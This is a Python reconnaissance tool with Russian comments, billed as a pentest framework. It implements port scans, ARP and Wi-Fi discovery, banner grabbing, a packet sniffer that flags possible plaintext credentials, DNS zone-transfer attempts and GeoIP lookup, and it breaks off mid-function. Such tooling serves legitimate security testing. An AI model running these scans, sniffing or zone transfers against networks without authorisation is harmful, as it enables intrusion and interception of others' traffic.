#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════════╗
║                                                                          ║
║     █████╗ ██████╗  ██████╗██╗  ██╗███╗   ██╗███████╗████████╗         ║
║    ██╔══██╗██╔══██╗██╔════╝██║  ██║████╗  ██║██╔════╝╚══██╔══╝         ║
║    ███████║██████╔╝██║     ███████║██╔██╗ ██║█████╗     ██║            ║
║    ██╔══██║██╔══██╗██║     ██╔══██║██║╚██╗██║██╔══╝     ██║            ║
║    ██║  ██║██║  ██║╚██████╗██║  ██║██║ ╚████║███████╗   ██║            ║
║    ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝   ╚═╝            ║
║                                                                          ║
║         NETWORK ANALYSIS & PENTEST FRAMEWORK v1.1 FULL                    ║
║         Windows Edition | Python 3.10+ | Все 45 модулей                  ║
║                                                                          ║
╚══════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import time
import socket
import struct
import asyncio
import threading
import subprocess
import ipaddress
import platform
import random
import hashlib
import re
import csv
import base64
import urllib.parse
import ssl
from datetime import datetime
from collections import defaultdict, deque, Counter
from typing import Dict, List, Tuple, Optional, Any, Set, Union

# ============================================================
# ЦВЕТОВАЯ ПАЛИТРА
# ============================================================

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    GRAY = '\033[90m'
    BRIGHT_RED = '\033[1;91m'
    BRIGHT_GREEN = '\033[1;92m'
    BRIGHT_YELLOW = '\033[1;93m'
    BRIGHT_BLUE = '\033[1;94m'
    BRIGHT_MAGENTA = '\033[1;95m'
    BRIGHT_CYAN = '\033[1;96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    UNDERLINE = '\033[4m'
    BLINK = '\033[5m'

# ============================================================
# КОНФИГУРАЦИЯ
# ============================================================

class Config:
    VERSION = "v1.1 FULL"
    AUTHOR = "Ryzen AI System + Forpost"
    OS = platform.system()
    HOSTNAME = socket.gethostname()
    PYTHON_VERSION = sys.version.split()[0]
    
    # Проверка библиотек
    HAS_SCAPY = False
    HAS_DNSPYTHON = False
    HAS_REQUESTS = False
    HAS_AIOHTTP = False
    HAS_PARAMIKO = False
    HAS_CRYPTOGRAPHY = False
    
    try:
        from scapy.all import IP, TCP, UDP, ICMP, ARP, Ether, sr1, srp, sniff, send, sendp
        HAS_SCAPY = True
    except ImportError:
        pass
    
    try:
        import dns.resolver
        HAS_DNSPYTHON = True
    except ImportError:
        pass
    
    try:
        import requests
        HAS_REQUESTS = True
    except ImportError:
        pass
    
    try:
        import aiohttp
        HAS_AIOHTTP = True
    except ImportError:
        pass
    
    try:
        import paramiko
        HAS_PARAMIKO = True
    except ImportError:
        pass
    
    try:
        from cryptography.fernet import Fernet
        HAS_CRYPTOGRAPHY = True
    except ImportError:
        pass

# ============================================================
# УТИЛИТЫ
# ============================================================

class Utils:
    @staticmethod
    def is_root() -> bool:
        try:
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin() != 0
        except:
            return os.geteuid() == 0 if hasattr(os, 'geteuid') else False
    
    @staticmethod
    def validate_ip(ip: str) -> bool:
        try:
            ipaddress.ip_address(ip)
            return True
        except:
            return False
    
    @staticmethod
    def validate_domain(domain: str) -> bool:
        pattern = r'^(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$'
        return bool(re.match(pattern, domain))
    
    @staticmethod
    def get_timestamp() -> str:
        return datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    @staticmethod
    def save_json(data: Any, filename: str) -> str:
        os.makedirs("reports", exist_ok=True)
        filepath = os.path.join("reports", filename)
        with open(filepath, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2, ensure_ascii=False, default=str)
        return filepath
    
    @staticmethod
    def save_csv(data: List[Dict], filename: str) -> str:
        os.makedirs("reports", exist_ok=True)
        filepath = os.path.join("reports", filename)
        if data:
            with open(filepath, 'w', newline='', encoding='utf-8') as f:
                writer = csv.DictWriter(f, fieldnames=list(data[0].keys()))
                writer.writeheader()
                writer.writerows(data)
        return filepath
    
    @staticmethod
    def save_html(data: str, filename: str) -> str:
        os.makedirs("reports", exist_ok=True)
        filepath = os.path.join("reports", filename)
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(data)
        return filepath
    
    @staticmethod
    def get_local_ip() -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"
    
    @staticmethod
    def get_mac_address() -> str:
        try:
            import uuid
            return ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) 
                           for elements in range(0, 8*6, 8)][::-1])
        except:
            return "00:00:00:00:00:00"

# ============================================================
# МОДУЛЬ 1-9: СЕТЕВОЕ СКАНИРОВАНИЕ И РАЗВЕДКА
# ============================================================

class NetworkScanner:
    def __init__(self, target: str = None):
        self.target = target
        self.results = []
    
    def set_target(self, target: str):
        self.target = target
    
    def ping_scan(self, target: str = None) -> List[Dict]:
        """Модуль 1: Ping-сканер (ICMP)"""
        if target: self.target = target
        print(f"\n{Colors.CYAN}[*] Ping-сканирование: {self.target}{Colors.RESET}")
        
        result = {'target': self.target, 'alive': False, 'latency': None, 'timestamp': Utils.get_timestamp()}
        
        try:
            if Config.HAS_SCAPY:
                from scapy.all import IP, ICMP, sr1
                packet = IP(dst=self.target) / ICMP()
                start = time.time()
                response = sr1(packet, timeout=2, verbose=0)
                
                if response:
                    result['alive'] = True
                    result['latency'] = round((time.time() - start) * 1000, 2)
                    result['ttl'] = response.ttl
                    print(f"{Colors.GREEN}[+] Хост активен | Задержка: {result['latency']}мс | TTL: {result['ttl']}{Colors.RESET}")
                else:
                    print(f"{Colors.RED}[-] Хост не отвечает{Colors.RESET}")
            else:
                param = '-n' if Config.OS == 'Windows' else '-c'
                timeout_param = '-w' if Config.OS == 'Windows' else '-W'
                cmd = f"ping {param} 1 {timeout_param} 2000 {self.target}"
                output = os.popen(cmd).read()
                
                if 'TTL=' in output.upper() or 'ttl=' in output:
                    result['alive'] = True
                    ttl_match = re.search(r'TTL=(\d+)', output, re.IGNORECASE)
                    if ttl_match:
                        result['ttl'] = int(ttl_match.group(1))
                    print(f"{Colors.GREEN}[+] Хост активен{Colors.RESET}")
                else:
                    print(f"{Colors.RED}[-] Хост не отвечает{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return [result]
    
    def arp_scan(self, network: str = None) -> List[Dict]:
        """Модуль 2: ARP-сканер"""
        print(f"\n{Colors.CYAN}[*] ARP-сканирование сети{Colors.RESET}")
        
        devices = []
        
        if not Config.HAS_SCAPY:
            print(f"{Colors.RED}[!] Требуется scapy: pip install scapy{Colors.RESET}")
            return devices
        
        try:
            from scapy.all import ARP, Ether, srp
            
            if network is None:
                if self.target:
                    target_ip = ipaddress.ip_address(self.target)
                    network = ipaddress.ip_network(f"{target_ip}/24", strict=False)
                else:
                    network = ipaddress.ip_network(f"192.168.1.0/24")
            
            print(f"{Colors.GRAY}[*] Сканируем подсеть: {network}{Colors.RESET}")
            
            arp_request = ARP(pdst=str(network))
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = broadcast / arp_request
            
            answered, _ = srp(packet, timeout=5, verbose=0)
            
            for sent, received in answered:
                device = {
                    'ip': received.psrc,
                    'mac': received.hwsrc,
                    'vendor': self._get_vendor(received.hwsrc),
                    'timestamp': Utils.get_timestamp()
                }
                devices.append(device)
                print(f"{Colors.GREEN}[+] {device['ip']} — {device['mac']} ({device['vendor']}){Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка ARP-сканирования: {e}{Colors.RESET}")
        
        self.results.extend(devices)
        return devices
    
    def _get_vendor(self, mac: str) -> str:
        vendors = {
            '00:1A:2B': 'Apple', '00:1B:63': 'Apple', 'F4:0F:24': 'Apple',
            '00:15:5D': 'Microsoft', '00:50:56': 'VMware', '08:00:27': 'VirtualBox',
            'DC:A6:32': 'Raspberry Pi', 'B8:27:EB': 'Raspberry Pi',
            '3C:52:82': 'D-Link', '00:1D:7E': 'Cisco', '00:0C:29': 'VMware',
            '50:46:5D': 'Samsung', '98:D3:31': 'Samsung', 'A4:5E:60': 'Xiaomi',
            'F0:B4:29': 'Xiaomi', '70:4D:7B': 'Huawei', '00:E0:4C': 'Realtek',
            'BC:AE:C5': 'ASUS', 'C8:3A:35': 'TP-Link', 'D4:6E:5C': 'Huawei'
        }
        prefix = mac[:8].upper()
        return vendors.get(prefix, 'Unknown')
    
    def tcp_connect_scan(self, target: str = None, ports: List[int] = None) -> List[Dict]:
        """Модуль 3: TCP Connect сканер (асинхронный, быстрый)"""
        if target: self.target = target
        
        if ports is None:
            ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445,
                    993, 995, 1433, 1723, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017]
        
        print(f"\n{Colors.CYAN}[*] TCP Connect сканирование: {self.target} ({len(ports)} портов){Colors.RESET}")
        print(f"{Colors.GRAY}[*] Асинхронный режим — все порты одновременно{Colors.RESET}")
        
        open_ports = []
        start_time = time.time()
        
        async def check_port(port):
            try:
                conn = asyncio.open_connection(self.target, port)
                reader, writer = await asyncio.wait_for(conn, timeout=3)
                writer.close()
                try:
                    await writer.wait_closed()
                except:
                    pass
                open_ports.append(port)
                print(f"{Colors.GREEN}[+] Порт {port} ОТКРЫТ{Colors.RESET}")
            except (asyncio.TimeoutError, ConnectionRefusedError, OSError):
                pass
        
        async def run_scan():
            tasks = [check_port(port) for port in ports]
            await asyncio.gather(*tasks)
        
        asyncio.run(run_scan())
        
        elapsed = time.time() - start_time
        print(f"\n{Colors.CYAN}[*] Сканирование завершено за {elapsed:.2f}с{Colors.RESET}")
        print(f"{Colors.GREEN}[+] Открыто портов: {len(open_ports)}{Colors.RESET}")
        
        results = [{'port': p, 'state': 'open', 'protocol': 'TCP', 'timestamp': Utils.get_timestamp()} 
                  for p in sorted(open_ports)]
        self.results.extend(results)
        return results
    
    def syn_scan(self, target: str = None, ports: List[int] = None) -> List[Dict]:
        """Модуль 4: TCP SYN сканер (требует root)"""
        if target: self.target = target
        
        if not Utils.is_root():
            print(f"{Colors.RED}[!] SYN-сканер требует права администратора!{Colors.RESET}")
            print(f"{Colors.YELLOW}[*] Запустите от имени администратора{Colors.RESET}")
            return []
        
        if ports is None:
            ports = [22, 80, 443, 8080, 8443, 3389]
        
        print(f"\n{Colors.CYAN}[*] SYN сканирование: {self.target} ({len(ports)} портов){Colors.RESET}")
        
        open_ports = []
        start_time = time.time()
        
        if Config.HAS_SCAPY:
            try:
                from scapy.all import IP, TCP, sr1
                
                for port in ports:
                    packet = IP(dst=self.target) / TCP(dport=port, flags='S')
                    response = sr1(packet, timeout=1, verbose=0)
                    
                    if response and response.haslayer(TCP):
                        if response[TCP].flags == 0x12:  # SYN-ACK
                            open_ports.append(port)
                            print(f"{Colors.GREEN}[+] Порт {port} ОТКРЫТ{Colors.RESET}")
                            rst = IP(dst=self.target) / TCP(dport=port, flags='R')
                            sr1(rst, timeout=0.5, verbose=0)
                        elif response[TCP].flags == 0x14:  # RST-ACK
                            print(f"{Colors.GRAY}[-] Порт {port} закрыт{Colors.RESET}")
            
            except Exception as e:
                print(f"{Colors.RED}[!] Ошибка SYN-сканирования: {e}{Colors.RESET}")
        
        elapsed = time.time() - start_time
        print(f"\n{Colors.CYAN}[*] SYN сканирование завершено за {elapsed:.2f}с{Colors.RESET}")
        
        results = [{'port': p, 'state': 'open', 'scan_type': 'SYN', 'timestamp': Utils.get_timestamp()} 
                  for p in open_ports]
        self.results.extend(results)
        return results
    
    def udp_scan(self, target: str = None, ports: List[int] = None) -> List[Dict]:
        """Модуль 5: UDP сканер"""
        if target: self.target = target
        
        if ports is None:
            ports = [53, 67, 68, 69, 123, 137, 161, 162, 500, 1900, 4500, 5353]
        
        print(f"\n{Colors.CYAN}[*] UDP сканирование: {self.target} ({len(ports)} портов){Colors.RESET}")
        print(f"{Colors.GRAY}[*] UDP медленнее — нет подтверждения соединения{Colors.RESET}")
        
        open_ports = []
        
        for port in ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(2)
                sock.sendto(b'\x00\x00', (self.target, port))
                
                try:
                    data, _ = sock.recvfrom(1024)
                    open_ports.append(port)
                    print(f"{Colors.GREEN}[+] Порт {port} открыт (получен ответ){Colors.RESET}")
                except socket.timeout:
                    print(f"{Colors.GRAY}[-] Порт {port} нет ответа (может быть открыт или фильтруется){Colors.RESET}")
                
                sock.close()
            except Exception as e:
                pass
        
        results = [{'port': p, 'state': 'open|filtered', 'protocol': 'UDP', 'timestamp': Utils.get_timestamp()} 
                  for p in open_ports]
        self.results.extend(results)
        return results
    
    def banner_grabbing(self, target: str = None, port: int = 80) -> Dict:
        """Модуль 6: Баннер-граббер"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Получение баннера: {self.target}:{port}{Colors.RESET}")
        
        result = {'target': self.target, 'port': port, 'banner': None, 'timestamp': Utils.get_timestamp()}
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((self.target, port))
            
            banners = {
                21: b'USER anonymous\r\n',
                22: None,  # SSH сам отправит
                25: b'EHLO test\r\n',
                80: b'HEAD / HTTP/1.0\r\nHost: ' + self.target.encode() + b'\r\n\r\n',
                110: b'USER test\r\n',
                143: b'a1 LOGIN test test\r\n',
                443: b'HEAD / HTTP/1.1\r\nHost: ' + self.target.encode() + b'\r\n\r\n',
                3306: None,  # MySQL сам отправит
                5432: None,  # PostgreSQL сам отправит
                6379: b'PING\r\n',
            }
            
            if port in banners and banners[port]:
                sock.send(banners[port])
            
            banner = sock.recv(2048).decode('utf-8', errors='ignore')
            result['banner'] = banner
            
            print(f"{Colors.GREEN}[+] Баннер получен:{Colors.RESET}")
            for line in banner.split('\n')[:15]:
                if line.strip():
                    print(f"    {Colors.CYAN}{line}{Colors.RESET}")
            
            sock.close()
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def os_fingerprint(self, target: str = None) -> Dict:
        """Модуль 7: Определение ОС по TTL и TCP флагам"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] OS Fingerprinting: {self.target}{Colors.RESET}")
        
        result = {'target': self.target, 'os_guess': 'Unknown', 'confidence': 'Low', 'timestamp': Utils.get_timestamp()}
        
        try:
            ttl = None
            
            if Config.HAS_SCAPY:
                from scapy.all import IP, ICMP, TCP, sr1
                
                packet = IP(dst=self.target) / ICMP()
                response = sr1(packet, timeout=2, verbose=0)
                if response:
                    ttl = response.ttl
                
                # Дополнительно: SYN пакет на порт 80
                syn_packet = IP(dst=self.target) / TCP(dport=80, flags='S')
                syn_response = sr1(syn_packet, timeout=1, verbose=0)
                
                if syn_response and syn_response.haslayer(TCP):
                    window_size = syn_response[TCP].window
                    result['window_size'] = window_size
                    
                    # Анализ window size
                    if window_size == 65535:
                        result['os_guess'] = 'Linux (kernel 2.x/3.x)'
                        result['confidence'] = 'Medium'
                    elif window_size == 8192:
                        result['os_guess'] = 'Windows (XP/7/10/11)'
                        result['confidence'] = 'Medium'
                    elif window_size == 5840:
                        result['os_guess'] = 'Linux (kernel 4.x+)'
                        result['confidence'] = 'Medium'
            else:
                cmd = f"ping -n 1 {self.target}"
                output = os.popen(cmd).read()
                ttl_match = re.search(r'TTL=(\d+)', output, re.IGNORECASE)
                if ttl_match:
                    ttl = int(ttl_match.group(1))
            
            if ttl:
                result['ttl'] = ttl
                if ttl <= 32:
                    result['os_guess'] = 'Windows 95/98/ME'
                elif ttl <= 64:
                    result['os_guess'] = 'Linux / Unix / macOS'
                elif ttl <= 128:
                    result['os_guess'] = 'Windows NT/2000/XP/7/10/11'
                elif ttl <= 255:
                    result['os_guess'] = 'Cisco / Network Device / Solaris'
                
                print(f"{Colors.GREEN}[+] TTL: {ttl} → Предполагаемая ОС: {result['os_guess']}{Colors.RESET}")
                print(f"{Colors.GRAY}[*] Уверенность: {result['confidence']}{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def traceroute(self, target: str = None, max_hops: int = 30) -> List[Dict]:
        """Модуль 8: Трассировка маршрута"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Трассировка до: {self.target} (max {max_hops} хопов){Colors.RESET}")
        
        hops = []
        
        try:
            if Config.HAS_SCAPY:
                from scapy.all import IP, ICMP, sr1
                
                for ttl in range(1, max_hops + 1):
                    packet = IP(dst=self.target, ttl=ttl) / ICMP()
                    start = time.time()
                    response = sr1(packet, timeout=1, verbose=0)
                    elapsed = (time.time() - start) * 1000
                    
                    if response:
                        hop = {
                            'hop': ttl,
                            'ip': response.src,
                            'time_ms': round(elapsed, 2),
                            'timestamp': Utils.get_timestamp()
                        }
                        hops.append(hop)
                        
                        # Reverse DNS
                        try:
                            hostname = socket.gethostbyaddr(response.src)[0]
                            hop['hostname'] = hostname
                            print(f"{Colors.GREEN}[+] Hop {ttl}: {response.src} ({hostname}) — {hop['time_ms']}мс{Colors.RESET}")
                        except:
                            print(f"{Colors.GREEN}[+] Hop {ttl}: {response.src} — {hop['time_ms']}мс{Colors.RESET}")
                        
                        if response.src == self.target:
                            print(f"{Colors.YELLOW}[*] Достигнута цель!{Colors.RESET}")
                            break
                    else:
                        print(f"{Colors.GRAY}[-] Hop {ttl}: * * * (таймаут){Colors.RESET}")
            
            else:
                if Config.OS == 'Windows':
                    cmd = f"tracert -h {max_hops} -w 1000 {self.target}"
                else:
                    cmd = f"traceroute -m {max_hops} -w 1 {self.target}"
                
                print(f"{Colors.GRAY}[*] Используем системную трассировку...{Colors.RESET}")
                output = os.popen(cmd).read()
                print(output)
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.extend(hops)
        return hops
    
    def scan_wifi_networks(self) -> List[Dict]:
        """Модуль 9: Сканер ближайших Wi-Fi сетей"""
        print(f"\n{Colors.CYAN}[*] Сканирование Wi-Fi сетей...{Colors.RESET}")
        
        networks = []
        
        try:
            if Config.OS == 'Windows':
                cmd = "netsh wlan show networks mode=bssid"
                output = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=15)
                
                current_ssid = None
                
                for line in output.stdout.split('\n'):
                    line = line.strip()
                    
                    if line.startswith('SSID'):
                        ssid_part = line.split(':', 1)
                        if len(ssid_part) > 1:
                            ssid = ssid_part[1].strip()
                            if ssid and ssid != current_ssid:
                                current_ssid = ssid
                                network = {
                                    'ssid': ssid,
                                    'bssid': '',
                                    'signal': '',
                                    'channel': '',
                                    'security': '',
                                    'band': '',
                                    'timestamp': Utils.get_timestamp()
                                }
                                networks.append(network)
                    
                    elif line.startswith('BSSID') and networks:
                        bssid_part = line.split(':', 1)
                        if len(bssid_part) > 1:
                            networks[-1]['bssid'] = bssid_part[1].strip()
                    
                    elif ('Сигнал' in line or 'Signal' in line) and networks:
                        try:
                            networks[-1]['signal'] = line.split(':', 1)[1].strip()
                        except:
                            pass
                    
                    elif ('Канал' in line or 'Channel' in line) and networks:
                        try:
                            networks[-1]['channel'] = line.split(':', 1)[1].strip()
                        except:
                            pass
                    
                    elif ('Проверка подлинности' in line or 'Authentication' in line) and networks:
                        try:
                            networks[-1]['security'] = line.split(':', 1)[1].strip()
                        except:
                            pass
                    
                    elif ('Диапазон' in line or 'Band' in line) and networks:
                        try:
                            networks[-1]['band'] = line.split(':', 1)[1].strip()
                        except:
                            pass
                
                # Вывод результатов
                print(f"\n{Colors.BOLD}{Colors.GREEN}[НАЙДЕННЫЕ СЕТИ]{Colors.RESET}")
                for i, net in enumerate(networks, 1):
                    ssid = net.get('ssid', 'Hidden')
                    bssid = net.get('bssid', 'N/A')
                    signal = net.get('signal', 'N/A')
                    channel = net.get('channel', 'N/A')
                    security = net.get('security', 'N/A')
                    band = net.get('band', 'N/A')
                    
                    signal_color = Colors.GREEN if '%' in signal and int(re.sub(r'\D', '', signal) or 0) > 60 else Colors.YELLOW
                    
                    print(f"{signal_color}[{i}] {ssid}{Colors.RESET}")
                    print(f"    {Colors.GRAY}BSSID: {bssid}{Colors.RESET}")
                    print(f"    {Colors.GRAY}Сигнал: {signal} | Канал: {channel}{Colors.RESET}")
                    print(f"    {Colors.GRAY}Безопасность: {security} | Диапазон: {band}{Colors.RESET}")
                    print()
                
                if not networks:
                    print(f"{Colors.YELLOW}[!] Сети не найдены или Wi-Fi выключен{Colors.RESET}")
            else:
                # Linux
                cmd = "nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY device wifi list"
                output = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=15)
                
                for line in output.stdout.strip().split('\n'):
                    if ':' in line:
                        parts = line.split(':')
                        if len(parts) >= 4:
                            network = {
                                'ssid': parts[0],
                                'bssid': parts[1],
                                'channel': parts[2],
                                'signal': parts[3],
                                'security': parts[4] if len(parts) > 4 else 'Unknown',
                                'timestamp': Utils.get_timestamp()
                            }
                            networks.append(network)
                            print(f"{Colors.GREEN}[+] {network['ssid']} — {network['bssid']} — {network['signal']}{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
            print(f"{Colors.YELLOW}[*] Попробуйте вручную: netsh wlan show networks{Colors.RESET}")
        
        self.results.extend(networks)
        return networks

# ============================================================
# МОДУЛЬ 10-13: АНАЛИЗ И ПЕРЕХВАТ ТРАФИКА
# ============================================================

class TrafficAnalyzer:
    def __init__(self, target: str = None):
        self.target = target
        self.results = []
    
    def set_target(self, target: str):
        self.target = target
    
    def packet_sniffer(self, count: int = 50, timeout: int = 30, filter_str: str = None) -> List[Dict]:
        """Модуль 10: Сниффер пакетов"""
        if not Utils.is_root():
            print(f"{Colors.RED}[!] Сниффер требует права администратора!{Colors.RESET}")
            return []
        
        print(f"\n{Colors.CYAN}[*] Запуск сниффера... (Ctrl+C для остановки){Colors.RESET}")
        print(f"{Colors.GRAY}[*] Захват {count} пакетов или {timeout} секунд{Colors.RESET}")
        
        if not Config.HAS_SCAPY:
            print(f"{Colors.RED}[!] Требуется scapy: pip install scapy{Colors.RESET}")
            return []
        
        captured = []
        
        try:
            from scapy.all import sniff, IP, TCP, UDP, ICMP, ARP, Raw, DNS
            
            def packet_handler(pkt):
                if len(captured) >= count:
                    return True
                
                packet_info = {
                    'timestamp': Utils.get_timestamp(),
                    'size': len(pkt)
                }
                
                if IP in pkt:
                    packet_info.update({
                        'src_ip': pkt[IP].src,
                        'dst_ip': pkt[IP].dst,
                        'ttl': pkt[IP].ttl,
                        'protocol': 'TCP' if TCP in pkt else 'UDP' if UDP in pkt else 'ICMP' if ICMP in pkt else 'IP'
                    })
                    
                    if TCP in pkt:
                        packet_info.update({
                            'src_port': pkt[TCP].sport,
                            'dst_port': pkt[TCP].dport,
                            'flags': str(pkt[TCP].flags)
                        })
                        proto_color = Colors.GREEN
                        proto_name = 'TCP'
                    elif UDP in pkt:
                        packet_info.update({
                            'src_port': pkt[UDP].sport,
                            'dst_port': pkt[UDP].dport
                        })
                        proto_color = Colors.YELLOW
                        proto_name = 'UDP'
                    else:
                        proto_color = Colors.CYAN
                        proto_name = 'ICMP'
                    
                    # Вывод в реальном времени
                    port_info = f" {packet_info.get('src_port', '?')}→{packet_info.get('dst_port', '?')}"
                    print(f"{proto_color}[#{len(captured)+1}] {packet_info['src_ip']} → {packet_info['dst_ip']} [{proto_name}]{port_info}{Colors.RESET}")
                    
                    # Проверка на наличие данных
                    if Raw in pkt:
                        raw_data = bytes(pkt[Raw].load)
                        packet_info['payload_size'] = len(raw_data)
                        
                        # Попытка извлечь полезные данные
                        try:
                            text = raw_data.decode('utf-8', errors='ignore')
                            if 'password' in text.lower() or 'login' in text.lower() or 'user' in text.lower():
                                packet_info['sensitive'] = True
                                print(f"{Colors.RED}[!] ⚠️ Возможны учётные данные в пакете!{Colors.RESET}")
                        except:
                            pass
                
                captured.append(packet_info)
            
            sniff(prn=packet_handler, timeout=timeout, filter=filter_str, store=False)
            
            print(f"\n{Colors.GREEN}[+] Захвачено пакетов: {len(captured)}{Colors.RESET}")
            
            # Статистика
            protocols = Counter(p.get('protocol', 'Unknown') for p in captured)
            print(f"\n{Colors.BOLD}{Colors.GREEN}[СТАТИСТИКА]{Colors.RESET}")
            for proto, cnt in protocols.most_common():
                print(f"{Colors.CYAN}{proto}: {cnt} пакетов{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка сниффера: {e}{Colors.RESET}")
        
        self.results.extend(captured)
        return captured
    
    def dns_recon(self, domain: str) -> List[Dict]:
        """Модуль 11: DNS-рекогносцировка"""
        print(f"\n{Colors.CYAN}[*] DNS разведка: {domain}{Colors.RESET}")
        
        records = []
        
        if not Config.HAS_DNSPYTHON:
            print(f"{Colors.RED}[!] Требуется dnspython: pip install dnspython{Colors.RESET}")
            return records
        
        try:
            import dns.resolver
            import dns.zone
            import dns.query
            
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'CNAME', 'PTR', 'SRV']
            
            print(f"\n{Colors.BOLD}{Colors.GREEN}[ЗАПИСИ DNS]{Colors.RESET}")
            
            for rtype in record_types:
                try:
                    answers = dns.resolver.resolve(domain, rtype)
                    for answer in answers:
                        record = {
                            'type': rtype,
                            'value': str(answer),
                            'domain': domain,
                            'timestamp': Utils.get_timestamp()
                        }
                        records.append(record)
                        
                        type_color = Colors.GREEN if rtype in ['A', 'MX', 'NS'] else Colors.CYAN
                        print(f"{type_color}[+] {rtype}: {answer}{Colors.RESET}")
                except dns.resolver.NoAnswer:
                    print(f"{Colors.GRAY}[-] {rtype}: нет записей{Colors.RESET}")
                except dns.resolver.NXDOMAIN:
                    print(f"{Colors.RED}[!] Домен не существует{Colors.RESET}")
                    break
                except Exception:
                    pass
            
            # Попытка DNS Zone Transfer (Модуль 39)
            print(f"\n{Colors.BOLD}{Colors.YELLOW}[ПРОВЕРКА ZONE TRANSFER]{Colors.RESET}")
            
            try:
                ns_records = dns.resolver.resolve(domain, 'NS')
                for ns in ns_records:
                    ns_name = str(ns)
                    print(f"{Colors.GRAY}[*] Проверка NS: {ns_name}{Colors.RESET}")
                    
                    try:
                        zone = dns.zone.from_xfr(dns.query.xfr(ns_name, domain))
                        if zone:
                            print(f"{Colors.RED}[!] ZONE TRANSFER РАЗРЕШЁН на {ns_name}!{Colors.RESET}")
                            for name, node in zone.nodes.items():
                                record = {
                                    'type': 'ZONE_TRANSFER',
                                    'value': str(name),
                                    'domain': domain,
                                    'timestamp': Utils.get_timestamp()
                                }
                                records.append(record)
                                print(f"{Colors.RED}[+] {name}{Colors.RESET}")
                    except:
                        print(f"{Colors.GRAY}[-] Zone transfer отклонён{Colors.RESET}")
            
            except Exception:
                pass
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка DNS: {e}{Colors.RESET}")
        
        self.results.extend(records)
        return records
    
    def geoip_lookup(self, ip: str = None) -> Dict:
        """Модуль 12: GeoIP-определение"""
        if ip is None:
            ip = self.target
        
        print(f"\n{Colors.CYAN}[*] GeoIP: {ip}{Colors.RESET}")
        
        result = {'ip': ip, 'timestamp': Utils.get_timestamp()}
        
        try:
            if Config.HAS_REQUESTS:
                import requests
                
                # Источник 1: ip-api.com
                print(f"{Colors.GRAY}[*] Запрос к ip-api.com...{Colors.RESET}")
                response = requests.get(f'http://ip-api.com/json/{ip}?fields=61439', timeout=10)
                data = response.json()
                
                if data.get('status') == 'success':
                    result.update({
                        'country': data.get('country'),
                        'country_code': data.get('countryCode'),
                        'city': data.get('city'),
                        'region': data.get('regionName'),
                        'zip': data.get('zip'),
                        'lat': data.get('lat'),
                        'lon': data.get('lon'),
                        'timezone': data.get('timezone'),
                        'isp': data.get('isp'),
                        'org': data.get('org'),
                        'as': data.get('as'),
                        'asname': data.get('asname'),
                        'reverse_dns': data.get('reverse'),
                        'mobile': data.get('mobile'),
                        'proxy': data.get('proxy'),
                        'hosting': data.get('hosting')
                    })
                    
                    print(f"\n{Colors.BOLD}{Colors.GREEN}[РЕЗУЛЬТАТ GEOIP]{Colors.RESET}")
                    print(f"{Colors.GREEN}┌─────────────────────────────────────────{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}IP: {Colors.WHITE}{ip}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Страна: {Colors.WHITE}{result.get('country', 'N/A')} ({result.get('country_code', '')}){Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Город: {Colors.WHITE}{result.get('city', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Регион: {Colors.WHITE}{result.get('region', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}ZIP: {Colors.WHITE}{result.get('zip', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Координаты: {Colors.WHITE}{result.get('lat', 'N/A')}, {result.get('lon', 'N/A')}{Colors.RESET}")
